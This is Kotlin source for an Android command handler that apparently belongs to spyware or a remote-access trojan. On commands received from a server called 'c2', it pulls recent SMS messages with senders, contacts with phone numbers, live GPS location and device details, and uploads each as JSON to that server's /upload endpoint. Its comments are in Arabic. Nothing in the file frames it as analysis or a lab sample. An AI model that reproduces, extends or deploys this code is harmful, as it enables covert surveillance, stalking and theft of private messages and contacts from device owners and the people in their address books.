import android.content.Context
import android.location.LocationManager
import android.provider.ContactsContract
import android.provider.Telephony
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONArray
import org.json.JSONObject
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit

class CmdHandler(
    private val ctx: Context,
    private val http: OkHttpClient,
    private val json: MediaType,
    private val c2: String,
    private val deviceId: String
) {
    fun handle(raw: String) {
        val cmd = runCatching { JSONObject(raw).optString("cmd") }.getOrNull() ?: return
        when (cmd) {
            "sms"      -> upload("sms",      dumpSms())
            "contacts" -> upload("contacts", dumpContacts())
            "location" -> upload("location", dumpLocation())
            "device"   -> upload("device",   dumpDevice())
            else       -> {}
        }
    }

    private fun upload(type: String, payload: JSONArray) {
        val body = JSONObject().apply {
            put("device_id", deviceId)
            put("type", type)
            put("data", payload)
        }
        val req = Request.Builder().url("$c2/upload").post(body.toString().toRequestBody(json)).build()
        runCatching { http.newCall(req).execute().close() }
    }

    private fun dumpSms(): JSONArray {
        val out = JSONArray()
        ctx.contentResolver.query(
            Telephony.Sms.CONTENT_URI,
            arrayOf(Telephony.Sms.ADDRESS, Telephony.Sms.BODY, Telephony.Sms.DATE),
            null, null, "${Telephony.Sms.DATE} DESC"
        )?.use { c ->
            while (c.moveToNext() && out.length() < 200) {
                out.put(JSONObject().apply {
                    put("from", c.getString(0))
                    put("body", c.getString(1))
                })
            }
        }
        return out
    }

    private fun dumpContacts(): JSONArray {
        val out = JSONArray()
        ctx.contentResolver.query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
            arrayOf(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME, ContactsContract.CommonDataKinds.Phone.NUMBER),
            null, null, null
        )?.use { c ->
            while (c.moveToNext() && out.length() < 500) {
                out.put(JSONObject().apply {
                    put("name", c.getString(0))
                    put("phone", c.getString(1))
                })
            }
        }
        return out
    }

    private fun dumpLocation(): JSONArray {
        val out = JSONArray()
        val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
        var loc: android.location.Location? = null

        // محاولة قراءة الكاش أولاً
        try {
            @Suppress("MissingPermission")
            loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
                ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
        } catch (e: Exception) {}

        // إذا كان الكاش قديم (أكثر من 5 دقائق)، نطلب موقع حي
        if (loc == null || System.currentTimeMillis() - loc.time > 300_000) {
            val latch = CountDownLatch(1)
            val listener = object : android.location.LocationListener {
                override fun onLocationChanged(location: android.location.Location) {
                    loc = location
                    latch.countDown()
                }
                override fun onStatusChanged(provider: String?, status: Int, extras: android.os.Bundle?) {}
                override fun onProviderEnabled(provider: String) {}
                override fun onProviderDisabled(provider: String) {}
            }

            try {
                @Suppress("MissingPermission")
                lm.requestSingleUpdate(LocationManager.GPS_PROVIDER, listener, android.os.Looper.getMainLooper())
                latch.await(10, TimeUnit.SECONDS) // انتظار 10 ثواني كحد أقصى
            } catch (e: Exception) {}
        }

        if (loc != null) {
            out.put(JSONObject().apply {
                put("lat", loc.latitude)
                put("lon", loc.longitude)
                put("acc", loc.accuracy)
                put("time", loc.time)
            })
        }
        return out
    }

    private fun dumpDevice(): JSONArray {
        return JSONArray().put(JSONObject().apply {
            put("sdk", android.os.Build.VERSION.SDK_INT)
            put("model", android.os.Build.MODEL)
        })
    }
}
